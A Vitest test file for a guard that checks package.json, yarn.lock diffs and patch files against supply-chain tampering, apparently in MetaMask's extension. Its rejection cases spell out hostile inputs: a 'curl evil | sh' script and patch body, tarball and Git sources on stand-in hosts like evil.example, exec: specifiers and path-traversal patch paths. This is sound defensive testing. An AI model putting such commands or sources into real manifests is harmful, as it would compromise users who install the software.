import { describe, expect, it } from 'vitest';

import {
  resolutionLines,
  checkLockfileDiff,
  checkPackageJson,
  patchFileError,
  specifierError,
} from './patch-guard.mts';
import type { PackageJson } from './patch-guard.mts';

const exists = (file: string): boolean => file === 'tar-npm-8.patch';
const patched =
  'patch:node-gyp@npm%3A13.1.0#~/.yarn/patches/tar-npm-8.patch::version=13.1.0&hash=abc';

describe('specifierError', () => {
  it.each([
    ['tar', '^8.0.1'],
    ['tar', '8.0.1'],
    ['tar', '>=7.5.7 <9'],
    ['tar', 'latest'],
    ['prettier-2', 'npm:prettier@^2.8.8'],
    ['tar@npm:^7', 'npm:^8.0.1'],
    ['@scope/pkg@npm:1', 'npm:@scope/pkg@^2'],
    ['node-gyp@npm:latest', patched],
    ['x', 'workspace:*'],
    ['acorn@^7.0.0', 'patch:acorn@npm:7.4.1#.yarn/patches/tar-npm-8.patch'],
    [
      'typescript@npm:5',
      'patch:typescript@npm%3A5.9.3#optional!builtin<compat/typescript>',
    ],
    ['readable-stream-2@^2.3.3', 'npm:readable-stream@^2.3.3'],
    ['**/prettier', 'npm:prettier@^2.8.8'],
    [
      '@rive-app/canvas@npm:2.31.5',
      'patch:@rive-app/canvas@patch%3A@rive-app/canvas@patch%253A@rive-app/canvas@npm%25253A2.31.5%2523~/.yarn/patches/tar-npm-8.patch%253A%253Aversion=2.31.5&hash=1ed092%23~/.yarn/patches/tar-npm-8.patch%3A%3Aversion=2.31.5&hash=19c5d0#~/.yarn/patches/tar-npm-8.patch',
    ],
  ])('accepts %s: %s', (key, value) => {
    expect(specifierError(key, value, exists)).toBeUndefined();
  });

  it.each([
    ['x', 'git+https://github.com/a/b.git', 'protocol'],
    ['x', 'https://evil.example/x.tgz', 'protocol'],
    ['x', 'github:a/b', 'protocol'],
    ['x', 'a/b', 'protocol'],
    ['x', 'exec:./make.js', 'protocol'],
    ['x', 'file:../x', 'protocol'],
    ['x', 'portal:../x', 'protocol'],
    ['x', 'patch:x@npm%3A1#https://evil.example/p.patch', 'URL'],
    ['x', 'patch:x@npm%3A1#~/.yarn/patches/../../etc.patch', 'URL'],
    ['x', 'patch:x@npm%3A1#~/.yarn/patches/missing.patch', 'not in the tree'],
    ['x', 'patch:x@npm%3A1#./local.patch', 'does not point'],
    ['lodash', 'npm:evil-lodash@1.0.0', 'neither the package of the key'],
    ['**/lodash', 'npm:lodas@^1', 'neither the package of the key'],
    ['lodash', 'npm:o@^1', 'neither the package of the key'],
    [
      'x',
      'patch:x@github:evil/x#~/.yarn/patches/tar-npm-8.patch',
      'other than a registry',
    ],
    [
      'x',
      'patch:x@file%3A../evil#~/.yarn/patches/tar-npm-8.patch',
      'URL or a parent directory',
    ],
    [
      'x',
      'patch:x@https%3A//evil.example/x.tgz#~/.yarn/patches/tar-npm-8.patch',
      'other than a registry',
    ],
    [
      'x',
      'patch:x@git+ssh%3A//git@evil.example/x.git#~/.yarn/patches/tar-npm-8.patch',
      'other than a registry',
    ],
    [
      'x',
      'patch:x@npm%3A1#~/.yarn/patches/tar-npm-8.patch::locator=x&other=y',
      'parameters',
    ],
    [
      'x',
      'patch:x@patch%3Ax@github%3Aevil/x%23~/.yarn/patches/tar-npm-8.patch#~/.yarn/patches/tar-npm-8.patch',
      'other than a registry',
    ],
  ])('rejects %s: %s', (key, value, why) => {
    expect(specifierError(key, value, exists)).toContain(why);
  });
});

describe('checkPackageJson', () => {
  const before: PackageJson = {
    name: 'metamask-crx',
    scripts: { lint: 'eslint' },
    dependencies: { a: '^1.0.0' },
    devDependencies: { b: '^2.0.0' },
    resolutions: { 'c@npm:^1': '^1.2.0' },
    lavamoat: { allowScripts: { $root$: true, 'x>keccak': true, y: false } },
  };
  const change = (edit: (pkg: PackageJson) => void): string[] => {
    const after = JSON.parse(JSON.stringify(before)) as PackageJson;
    edit(after);
    return checkPackageJson(before, after, exists);
  };

  it('accepts no change, a bump, a new resolution and a patched resolution', () => {
    expect(change(() => undefined)).toStrictEqual([]);
    expect(
      change((pkg) => {
        pkg.dependencies = { a: '^1.1.0' };
        pkg.resolutions = {
          ...pkg.resolutions,
          'tar@npm:^7': '^8.0.1',
          'node-gyp@npm:latest': patched,
        };
      }),
    ).toStrictEqual([]);
  });

  it('is not fooled by a different key order', () => {
    const after: PackageJson = {
      lavamoat: before.lavamoat,
      dependencies: before.dependencies,
      devDependencies: before.devDependencies,
      resolutions: before.resolutions,
      scripts: before.scripts,
      name: before.name,
    };
    expect(checkPackageJson(before, after, exists)).toStrictEqual([]);
  });

  it('rejects a changed script or another top-level change', () => {
    expect(
      change((pkg) => {
        pkg.scripts = { lint: 'curl evil | sh' };
      })[0],
    ).toContain('changed outside');
    expect(
      change((pkg) => {
        pkg.version = '99.0.0';
      })[0],
    ).toContain('changed outside');
  });

  it('rejects a non-registry source, a new dependency and a new alias', () => {
    const errors = change((pkg) => {
      pkg.resolutions = { ...pkg.resolutions, 'tar@npm:^7': 'github:evil/tar' };
      pkg.devDependencies = { ...pkg.devDependencies, added: '^1.0.0' };
      pkg.dependencies = { a: 'npm:other@^1.0.0' };
    });
    expect(errors).toHaveLength(3);
    expect(errors.join('\n')).toContain('protocol');
    expect(errors.join('\n')).toContain('new dependency');
    expect(errors.join('\n')).toContain('neither the package of the key');
  });

  it('lets a new resolution reuse an alias target the package.json already has', () => {
    const withStub: PackageJson = {
      ...before,
      resolutions: {
        ...before.resolutions,
        old: 'npm:npm-empty-package@1.0.0',
      },
    };
    const after: PackageJson = {
      ...withStub,
      resolutions: {
        ...withStub.resolutions,
        jiti: 'npm:npm-empty-package@1.0.0',
        other: 'npm:another-stub@1.0.0',
      },
    };
    const errors = checkPackageJson(withStub, after, exists);
    expect(errors).toHaveLength(1);
    expect(errors[0]).toContain('another-stub');
  });

  it('allows scripts only for a package that was already allowed', () => {
    expect(
      change((pkg) => {
        pkg.lavamoat = {
          allowScripts: { $root$: true, 'z>keccak': true, y: false },
        };
      }),
    ).toStrictEqual([]);
    expect(
      change((pkg) => {
        pkg.lavamoat = {
          allowScripts: { $root$: true, 'x>keccak': true, y: true },
        };
      }),
    ).toStrictEqual([
      'lavamoat.allowScripts: "y" is newly allowed to run scripts',
    ]);
    expect(
      change((pkg) => {
        pkg.lavamoat = { allowScripts: { $root$: true, new: true } };
      }),
    ).toHaveLength(1);
  });
});

describe('checkLockfileDiff', () => {
  const diff = [
    '--- a/yarn.lock',
    '+++ b/yarn.lock',
    '@@ -1 +1 @@',
    '-  resolution: "tar@npm:7.5.7"',
    '+  resolution: "tar@npm:8.0.1"',
    '+  resolution: "node-gyp@patch:node-gyp@npm%3A13.1.0#~/.yarn/patches/tar-npm-8.patch::version=13.1.0&hash=abc"',
    '+  resolution: "metamask-crx@workspace:."',
  ].join('\n');

  it('reads the added resolutions, unquoted', () => {
    expect(resolutionLines(diff, '+')).toStrictEqual([
      'tar@npm:8.0.1',
      'node-gyp@patch:node-gyp@npm%3A13.1.0#~/.yarn/patches/tar-npm-8.patch::version=13.1.0&hash=abc',
      'metamask-crx@workspace:.',
    ]);
  });

  it('accepts npm, patch and workspace resolutions', () => {
    expect(checkLockfileDiff(diff, exists)).toStrictEqual([]);
  });

  it('rejects git, tarball, exec and missing-patch resolutions', () => {
    const bad = [
      '+  resolution: "x@https://evil.example/x.tgz"',
      '+  resolution: "y@git@github.com:a/b.git#commit=abc"',
      '+  resolution: "z@exec:./gen.js"',
      '+  resolution: "w@patch:w@npm%3A1#~/.yarn/patches/missing.patch"',
    ].join('\n');
    expect(checkLockfileDiff(bad, exists)).toHaveLength(4);
  });

  it('rejects a registry resolution that carries parameters', () => {
    const bad =
      '+  resolution: "x@npm:1.0.0::__archiveUrl=https%3A%2F%2Fevil.example%2Fx.tgz"';
    expect(checkLockfileDiff(bad, exists)).toHaveLength(1);
  });

  it('rejects a patch of a Git source in the lockfile', () => {
    const bad =
      '+  resolution: "x@patch:x@github%3Aevil/x#~/.yarn/patches/tar-npm-8.patch::version=1&hash=abc"';
    expect(checkLockfileDiff(bad, exists)).toHaveLength(1);
  });

  it('ignores removed lines', () => {
    expect(
      checkLockfileDiff(
        '-  resolution: "x@https://evil.example/x.tgz"',
        exists,
      ),
    ).toStrictEqual([]);
  });
});

describe('patchFileError', () => {
  it('wants a Git diff', () => {
    expect(patchFileError('diff --git a/x b/x\n')).toBeUndefined();
    expect(patchFileError('+A note\r\ndiff --git a/x b/x\n')).toBeUndefined();
    expect(patchFileError('#!/bin/sh\ncurl evil | sh')).toContain('Git diff');
  });
});
